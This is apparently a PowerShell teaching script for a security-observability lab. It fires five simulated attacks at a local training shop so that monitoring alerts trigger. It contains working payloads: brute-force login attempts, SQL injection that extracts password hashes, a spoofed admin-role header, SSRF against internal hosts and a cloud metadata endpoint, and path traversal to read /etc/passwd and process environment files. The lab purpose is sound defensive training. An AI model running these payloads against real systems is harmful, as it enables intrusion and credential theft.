<#
.SYNOPSIS
  Simula cinco ataques contra Andes Market para la sesión 8 (observabilidad para seguridad).
.DESCRIPTION
  Ataca SOLO el ambiente local (gateway en http://localhost:8081). Cada ataque se reparte en varios
  segundos para que Prometheus alcance a ver crecer los contadores (ver la nota de increase() en reglas.yml).
  Compatible con Windows PowerShell 5.1 y PowerShell 7.
.EXAMPLE
  .\lab\observabilidad\simular-ataque.ps1
  .\lab\observabilidad\simular-ataque.ps1 -Escenario FuerzaBruta
#>
param(
  [ValidateSet('Todos', 'FuerzaBruta', 'InyeccionSQL', 'Backoffice', 'SSRF', 'Recorrido')]
  [string]$Escenario = 'Todos',
  [string]$Gateway = 'http://localhost:8081'
)

$ErrorActionPreference = 'Stop'

function Titulo($texto) { Write-Host ''; Write-Host "=== $texto ===" -ForegroundColor Cyan }

# Devuelve el código HTTP sin lanzar excepción (en PowerShell 5.1 un 4xx o 5xx lanza WebException)
function Pedir {
  param([string]$Metodo = 'GET', [string]$Ruta, $Cuerpo = $null, [hashtable]$Encabezados = @{}, [int]$Espera = 15)
  $p = @{ Uri = "$Gateway$Ruta"; Method = $Metodo; Headers = $Encabezados; UseBasicParsing = $true; TimeoutSec = $Espera }
  if ($null -ne $Cuerpo) { $p.Body = ($Cuerpo | ConvertTo-Json -Compress); $p.ContentType = 'application/json' }
  try {
    $r = Invoke-WebRequest @p
    return [int]$r.StatusCode
  } catch [System.Net.WebException] {
    if ($_.Exception.Response) { return [int]$_.Exception.Response.StatusCode }
    return 'sin respuesta'
  } catch {
    if ($_.Exception.Response) { return [int]$_.Exception.Response.StatusCode }
    return 'sin respuesta'
  }
}

function Token($email, $clave) {
  $r = Invoke-RestMethod -Method Post -Uri "$Gateway/api/identity/login" -ContentType 'application/json' `
       -Body (@{ email = $email; password = $clave } | ConvertTo-Json -Compress)
  return $r.token
}

try { Invoke-RestMethod "$Gateway/health" -TimeoutSec 5 | Out-Null }
catch { Write-Host "No responde $Gateway. Levante Andes Market con el override de logs (ver la guía, paso D2)." -ForegroundColor Red; exit 1 }

$inicio = Get-Date
Write-Host "Inicio: $($inicio.ToString('HH:mm:ss'))  ·  anótelo para buscar en Grafana" -ForegroundColor Yellow

# 1 ----------------------------------------------------------------------------------------------
if ($Escenario -in 'Todos', 'FuerzaBruta') {
  Titulo '1 · Fuerza bruta contra admin@andesmarket.local (40 intentos, ~40 s)'
  $claves = 'admin', '123456', 'password', 'Andes2026', 'andesmarket', 'Admin2026', 'qwerty', 'Peru2026!'
  for ($i = 1; $i -le 40; $i++) {
    $clave = $claves[$i % $claves.Count] + $i
    $c = Pedir -Metodo POST -Ruta '/api/identity/login' -Cuerpo @{ email = 'admin@andesmarket.local'; password = $clave }
    Write-Host -NoNewline "$c "
    Start-Sleep -Milliseconds 900
  }
  $c = Pedir -Metodo POST -Ruta '/api/identity/login' -Cuerpo @{ email = 'admin@andesmarket.local'; password = 'Admin123!' }
  Write-Host ''
  Write-Host "Intento 41 con la clave correcta: $c  (un login correcto después de muchos fallidos)" -ForegroundColor Yellow
}

# 2 ----------------------------------------------------------------------------------------------
if ($Escenario -in 'Todos', 'InyeccionSQL') {
  Titulo '2 · Inyección SQL en la búsqueda del catálogo (6 pruebas, ~30 s)'
  $cargas = "'", "cafe'", "' OR 1=1--", "' UNION SELECT 1--", "' UNION SELECT Id, Email, PasswordHash, 0, 0 FROM seg.Usuarios--", "x' AND 1=CONVERT(int, @@version)--"
  foreach ($carga in $cargas) {
    $c = Pedir -Ruta ("/api/catalog/productos?buscar=" + [uri]::EscapeDataString($carga))
    Write-Host ("{0,-5} {1}" -f $c, $carga)
    Start-Sleep -Seconds 5
  }
  Write-Host "Fíjese: la carga que FUNCIONA devuelve 200 y no deja error en el log." -ForegroundColor Yellow
}

$tokenAna = $null
if ($Escenario -in 'Todos', 'Backoffice', 'SSRF', 'Recorrido') { $tokenAna = Token 'ana@cliente.pe' 'Ana2026!' }

# 3 ----------------------------------------------------------------------------------------------
if ($Escenario -in 'Todos', 'Backoffice') {
  Titulo '3 · Ana (cliente) busca el backoffice de pedidos (8 intentos y el encabezado X-Rol)'
  $auth = @{ Authorization = "Bearer $tokenAna" }
  for ($i = 1; $i -le 8; $i++) {
    $c = Pedir -Ruta '/api/orders/admin/pedidos' -Encabezados $auth
    Write-Host -NoNewline "$c "
    Start-Sleep -Seconds 2
  }
  $c = Pedir -Ruta '/api/orders/admin/pedidos' -Encabezados @{ Authorization = "Bearer $tokenAna"; 'X-Rol' = 'admin' }
  Write-Host ''
  Write-Host "Con el encabezado X-Rol: admin -> $c  (control de acceso en manos del cliente)" -ForegroundColor Yellow
}

# 4 ----------------------------------------------------------------------------------------------
if ($Escenario -in 'Todos', 'SSRF') {
  Titulo '4 · SSRF con «probar webhook» (5 destinos internos, ~25 s)'
  $auth = @{ Authorization = "Bearer $tokenAna" }
  $destinos = 'http://identity:8080/swagger/v1/swagger.json', 'http://catalog:8080/health', 'http://orders:8080/api/orders/admin/pedidos',
              'http://azurite:10000/devstoreaccount1?comp=list', 'http://169.254.169.254/metadata/instance?api-version=2021-02-01'
  foreach ($d in $destinos) {
    $c = Pedir -Metodo POST -Ruta '/api/notifications/probar' -Cuerpo @{ url = $d } -Encabezados $auth -Espera 5
    Write-Host ("{0,-13} {1}" -f $c, $d)
    Start-Sleep -Seconds 5
  }
}

# 5 ----------------------------------------------------------------------------------------------
if ($Escenario -in 'Todos', 'Recorrido') {
  Titulo '5 · Recorrido de directorios en la descarga de documentos (4 pruebas)'
  $auth = @{ Authorization = "Bearer $tokenAna" }
  foreach ($r in '../../../../etc/passwd', '..%2F..%2F..%2Fapp%2Fappsettings.json', '../../proc/self/environ', '%2e%2e/%2e%2e/etc/hostname') {
    $c = Pedir -Ruta "/api/documents/descargar?ruta=$r" -Encabezados $auth
    Write-Host ("{0,-5} {1}" -f $c, $r)
    Start-Sleep -Seconds 3
  }
}

$fin = Get-Date
Write-Host ''
Write-Host ("Fin: {0}  ·  duración {1:n0} s" -f $fin.ToString('HH:mm:ss'), ($fin - $inicio).TotalSeconds) -ForegroundColor Yellow
Write-Host 'Ahora: Grafana -> Andes Market · Seguridad, y http://localhost:9090/alerts'
